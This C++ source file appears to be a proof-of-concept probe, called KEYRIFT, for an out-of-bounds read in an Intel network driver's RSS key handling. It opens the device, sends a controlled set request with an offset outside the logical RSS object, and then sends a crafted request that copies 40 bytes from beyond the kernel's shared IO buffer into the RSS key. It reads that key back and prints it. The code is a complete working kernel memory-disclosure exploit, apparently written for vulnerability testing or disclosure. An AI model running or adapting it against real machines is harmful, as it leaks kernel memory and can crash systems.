// KEYRIFT: the RSS key offset is not bounded to the declared input object.
// The controlled case proves the parser accepts an out-of-object offset; the
// second case reads 40 bytes beyond the shared METHOD_BUFFERED allocation.
#include "../common/intelpro.hpp"

#include <algorithm>
#include <cwchar>

namespace {

std::vector<BYTE> key_from_query(HANDLE device) {
    const auto q = intelpro::query(device, intelpro::kRssOid);
    intelpro::print_result("RSS_KEY_QUERY", q);
    if (!q.ok || q.status != 0 || q.bytes < 12 || q.length < 0x28 ||
        q.length > q.bytes - 12)
        throw std::runtime_error("RSS key query failed");
    std::vector<BYTE> p(q.output.begin() + 12, q.output.begin() + 12 + q.length);
    const WORD n = intelpro::read<WORD>(p, 0x14);
    const DWORD at = intelpro::read<DWORD>(p, 0x18);
    if (n != 40 || at > p.size() || n > p.size() - at)
        throw std::runtime_error("unexpected RSS key layout");
    return std::vector<BYTE>(p.begin() + at, p.begin() + at + n);
}

std::vector<BYTE> request(const std::vector<BYTE>& baseline, DWORD key_offset,
                          size_t actual_size) {
    std::vector<BYTE> p(actual_size);
    std::memcpy(p.data(), baseline.data(), 0x28);
    intelpro::write<WORD>(p, 4, 0x0007);  // key-only update
    intelpro::write<WORD>(p, 0x14, 40);
    intelpro::write<DWORD>(p, 0x18, key_offset);
    return p;
}

}  // namespace

int wmain(int argc, wchar_t** argv) {
    if (argc != 3 || std::wcscmp(argv[1], L"--probe") != 0) {
        std::puts("usage: keyrift.exe --probe <device-path>  (kernel OOB read may crash)");
        return 2;
    }
    if (!intelpro::require_medium()) return 3;
    HANDLE device = intelpro::open_device(argv[2]);
    if (device == INVALID_HANDLE_VALUE) return 4;

    int result = 5;
    std::vector<BYTE> baseline;
    bool needs_restore = false;
    try {
        baseline = intelpro::rss_baseline(device);
        const auto original_key = key_from_query(device);
        const DWORD logical = static_cast<DWORD>(baseline.size());

        // Positive control: offset 0x300 lies outside the 592-byte logical RSS
        // object, but all 40 marker bytes are present in the actual IO buffer.
        auto controlled = request(baseline, 0x300, 0x328);
        for (unsigned i = 0; i < 40; ++i)
            controlled[0x300 + i] = static_cast<BYTE>(0xa0 + i);
        const auto c = intelpro::set(device, intelpro::kRssOid, controlled,
                                     logical, 832);
        intelpro::print_result("CONTROL_SET", c);
        needs_restore = true;  // A failed IOCTL may still have changed RSS.
        bool control_ok = false;
        if (c.ok && c.status == 0) {
            const auto key = key_from_query(device);
            control_ok = std::equal(key.begin(), key.end(),
                                    controlled.begin() + 0x300);
        }
        std::printf("CONTROL_MARKER_MATCH|%u\n", control_ok);
        const bool restored_after_control = intelpro::restore_rss(device, baseline);
        needs_restore = !restored_after_control;
        if (!control_ok || !restored_after_control)
            throw std::runtime_error("control or restore failed");

        // The set input is 12+592=604 bytes; output capacity 640 makes the
        // shared SystemBuffer 640 bytes. Source = 12+0x274 = +0x280, so the
        // 40-byte key copy begins exactly beyond that allocation.
        auto probe = request(baseline, 0x274, baseline.size());
        std::printf("PROBE|logical=%lu|actual=%zu|output_capacity=640|key_offset=0x274\n",
                    logical, probe.size());
        std::fflush(stdout);
        const auto p = intelpro::set(device, intelpro::kRssOid, probe,
                                     logical, 640);
        intelpro::print_result("PROBE_SET", p);
        needs_restore = true;
        if (p.ok && p.status == 0) {
            const auto key = key_from_query(device);
            intelpro::print_hex("KEY_BYTES", key.data(), key.size());
        }
        const bool restored = intelpro::restore_rss(device, baseline);
        needs_restore = !restored;
        const bool original = key_from_query(device) == original_key;
        std::printf("FINAL_RESTORE_MATCH|%u\n", restored && original);
        result = restored && original && p.ok && p.status == 0 ? 0 : 6;
    } catch (const std::exception& e) {
        std::printf("ERROR|%s\n", e.what());
    }
    if (needs_restore && !baseline.empty())
        intelpro::restore_rss(device, baseline);
    CloseHandle(device);
    return result;
}
